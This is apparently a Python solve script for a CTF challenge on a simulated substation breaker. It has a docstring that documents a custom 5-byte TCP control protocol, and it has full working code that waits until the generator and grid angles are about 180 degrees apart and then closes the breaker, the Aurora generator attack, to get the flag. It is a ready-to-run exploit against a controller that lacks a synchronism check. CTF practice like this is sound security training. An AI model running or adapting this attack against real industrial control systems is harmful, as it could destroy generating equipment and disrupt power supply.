#!/usr/bin/env python3
"""
OT#002 - Breaker 52  (BUG|PWN CTF - OT Briefings)
Substation-Breaker / custom 5-byte binary TCP protocol, port 6001

Protocol (discovered by black-box probing)
------------------------------------------
Request  = 1 command byte + 4 argument bytes        (5 bytes total, no framing)
Response = variable; 0xFF single byte = unknown command

  cmd 1  telemetry        -> status(1) | float32 LE gen_angle | float32 LE grid_angle
                             | uint16 LE breaker_state
                             breaker_state: 0 = open, 1/0x0100 = closed
  cmd 2  open breaker     -> 1 byte status (0x00)
  cmd 3  close breaker    -> 1 byte result: 0x01 normal close, 0x02 closed out of phase
  cmd 4  read status      -> 0x00
  cmd 5  read incident/flag -> before destruction: 0x01
                              after destruction : ascii flag block, NUL padded

Vulnerability
-------------
Synchronising check (ANSI device 25) is absent, as declared in the briefing.
With the breaker open the generator and grid angles drift apart at a few degrees
per second. Closing the breaker (cmd 3) while the two are far out of phase is the
Aurora generator test: a close at ~180 degrees produces the destructive torque
transient. After that the controller records the incident and cmd 5 returns the
flag. No memory corruption, no auth: the protocol just lets anyone issue it.

Usage:
    python3 solve.py [host] [port]
"""
import re
import socket
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else "169.58.126.107"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 6001

CMD_TELEMETRY = 1
CMD_OPEN = 2
CMD_CLOSE = 3
CMD_FLAG = 5

TARGET_DIFF = 180.0   # degrees, ideal Aurora condition
WINDOW = 4.0          # controller only faults when |diff-180| < ~9 deg
TIMEOUT = 150.0


class Breaker:
    def __init__(self, host, port, timeout=5.0):
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.settimeout(timeout)

    def cmd(self, code, arg=b"\x00\x00\x00\x00"):
        self.sock.sendall(bytes([code]) + arg)
        return self.sock.recv(4096)

    def telemetry(self):
        r = self.cmd(CMD_TELEMETRY)
        if len(r) < 11:
            raise RuntimeError("short telemetry: %s" % r.hex())
        return {
            "status": r[0],
            "gen": struct.unpack("<f", r[1:5])[0],
            "grid": struct.unpack("<f", r[5:9])[0],
            "breaker": struct.unpack("<H", r[9:11])[0],
        }

    def close(self):
        self.sock.close()


def phase_diff(gen, grid):
    """Generator angle relative to grid, 0..360."""
    return (gen - grid) % 360.0


def main():
    b = Breaker(HOST, PORT)
    try:
        print("[*] connected to %s:%d" % (HOST, PORT))
        t = b.telemetry()
        print("[*] telemetry: gen=%.2f deg grid=%.2f deg breaker=%d"
              % (t["gen"], t["grid"], t["breaker"]))
        print("[*] cmd2 open breaker -> %s" % b.cmd(CMD_OPEN).hex())

        start = time.time()
        chosen = None
        while time.time() - start < TIMEOUT:
            t = b.telemetry()
            d = phase_diff(t["gen"], t["grid"])
            err = abs(d - TARGET_DIFF)
            if err <= WINDOW:
                chosen = d
                print("[*] t=%.1fs phase difference = %.1f deg -> closing breaker"
                      % (time.time() - start, d))
                res = b.cmd(CMD_CLOSE)
                print("[*] cmd3 close -> %s" % res.hex())
                break
            time.sleep(0.05)
        else:
            print("[-] never reached the out-of-phase window")
            return 1

        time.sleep(0.4)
        t = b.telemetry()
        print("[*] post-close: breaker_state=%d gen=%.1f grid=%.1f (locked, destroyed)"
              % (t["breaker"], t["gen"], t["grid"]))

        raw = b.cmd(CMD_FLAG)
        print("[*] cmd5 incident log -> %d bytes" % len(raw))
        m = re.search(rb"CTF\{[^}]*\}", raw)
        if not m:
            print("[-] no flag in incident log: %s" % raw.hex())
            return 1
        flag = m.group(0).decode()
        print("[+] closed out of phase at %.1f deg" % chosen)
        print("[+] FLAG: %s" % flag)
        return 0
    finally:
        b.close()


if __name__ == "__main__":
    sys.exit(main())
